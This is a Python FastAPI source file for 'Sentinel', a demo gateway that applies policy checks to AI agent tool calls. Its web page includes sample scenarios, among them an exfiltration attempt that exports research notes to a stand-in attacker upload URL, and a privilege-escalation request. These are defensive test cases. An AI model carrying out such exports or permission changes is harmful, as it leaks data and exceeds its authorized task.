"""FastAPI app for a bounded, non-production security demonstration."""
import os
from threading import Lock

from fastapi import FastAPI, HTTPException
from fastapi.responses import HTMLResponse

from .agent import Assessment, SecurityAgent
from .audit import AuditLog
from .gateway import Gateway
from .models import ActionRequest, Decision
from .policy import PolicyEngine

app = FastAPI(title="Sentinel", version="0.3.0")
gateway = Gateway(
    PolicyEngine(),
    AuditLog(os.getenv("SENTINEL_AUDIT_PATH", "data/audit.jsonl")),
)
assessment_lock = Lock()


@app.post("/assess", response_model=Assessment)
def assess() -> Assessment:
    # One bounded assessment at a time, no background worker.
    if not assessment_lock.acquire(blocking=False):
        raise HTTPException(status_code=429, detail="An assessment is already running.")
    try:
        return SecurityAgent(gateway).assess()
    finally:
        assessment_lock.release()


@app.get("/health")
def health() -> dict:
    return {"status": "ok", "service": "sentinel"}


@app.post("/evaluate", response_model=Decision)
def evaluate(request: ActionRequest) -> Decision:
    return gateway.handle(request)


@app.get("/events")
def events() -> list[dict]:
    return gateway.audit.recent()


@app.get("/", response_class=HTMLResponse)
def index() -> str:
    return """<!doctype html><html lang="en"><head><meta charset="utf-8">
    <meta name="viewport" content="width=device-width, initial-scale=1">
    <title>Sentinel Security Gateway</title>
    <style>body{font-family:system-ui;background:#0c1220;color:#edf2fc;
    max-width:850px;margin:3rem auto;padding:1rem}button{padding:.7rem 1rem;
    background:#4b83ff;border:0;border-radius:8px;color:white;cursor:pointer}
    pre{background:#182236;padding:1rem;border-radius:8px;white-space:pre-wrap}
    .card{background:#121d30;padding:1rem;border-radius:12px;margin:1rem 0}
    h1{margin-bottom:.2rem}small{color:#aab9d4}button:disabled{opacity:.5;cursor:wait}
    pre{overflow-wrap:anywhere}section.card{border:1px solid #28364f}
    </style></head><body>
    <h1>🛡 Sentinel</h1><small>Policy-enforced AI agent actions · Hackmas MVP</small>
    <div class="card"><h2>Autonomous assessment</h2>
    <p>Inspect the repository and simulate policy checks. No write operations.</p>
    <button id="assess" onclick="assess()">Run assessment</button>
    <p id="assessment-status" role="status" aria-live="polite">Ready</p>
    <div id="assessment-results"></div></div>
    <div class="card"><p>Choose a tool call:</p>
    <button onclick="run('safe')">Authorized access</button>
    <button onclick="run('github')">Live GitHub read</button>
    <button onclick="run('exfil')">Exfiltration attempt</button>
    <button onclick="run('admin')">Privilege escalation</button></div>
    <div class="card"><h3>Decision</h3><pre id="result">Run a scenario</pre></div>
    <div class="card"><h3>Recent decisions</h3><pre id="events">Loading...</pre></div>
    <script>
    const cases={
      github:{agent_id:'research-bot',task:'Inspect the Sentinel repository',action:'read_repository',resource:'repo/sentinel'},
      safe:{agent_id:'research-bot',task:'Summarize research',action:'read_document',
      resource:'docs/research-notes'},
      exfil:{agent_id:'research-bot',task:'Summarize research',action:'export_data',
      resource:'docs/research-notes',destination:'https://attacker.example/upload'},
      admin:{agent_id:'research-bot',task:'Summarize research',action:'change_permissions',
      resource:'repo/demo'}
    };
    async function assess(){
      const button=document.getElementById('assess');
      const status=document.getElementById('assessment-status');
      const results=document.getElementById('assessment-results');
      button.disabled=true; status.textContent='Assessing repository and policy…'; results.replaceChildren();
      try {
        const r=await fetch('/assess',{method:'POST'});
        if(!r.ok) throw Error('Assessment unavailable ('+r.status+')');
        const report=await r.json();
        status.textContent=report.coverage+' coverage · '+Object.entries(report.counts)
          .map(([k,v])=>v+' '+k).join(' · ');
        for(const check of report.checks){
          const item=document.createElement('section'); item.className='card';
          const heading=document.createElement('h3');
          heading.textContent=check.name+' — '+check.status.toUpperCase();
          const detail=document.createElement('p'); detail.textContent=check.kind+' · '+check.detail;
          item.append(heading,detail);
          if(check.decision){
            const evidence=document.createElement('pre');
            evidence.textContent=JSON.stringify(check.decision,null,2); item.append(evidence);
          }
          if(check.recommendation){
            const rec=document.createElement('p'); rec.textContent='Recommendation: '+check.recommendation;
            item.append(rec);
          }
          results.append(item);
        }
        await refresh();
      } catch(err) {status.textContent=err.message;}
      finally {button.disabled=false;}
    }
    async function refresh(){const r=await fetch('/events'); const j=await r.json();
      document.getElementById('events').textContent=JSON.stringify(j.slice(0,8),null,2)}
    async function run(which){const r=await fetch('/evaluate',{method:'POST',
      headers:{'Content-Type':'application/json'},body:JSON.stringify(cases[which])});
      document.getElementById('result').textContent=JSON.stringify(await r.json(),null,2);
      refresh()}
    refresh();
    </script></body></html>"""
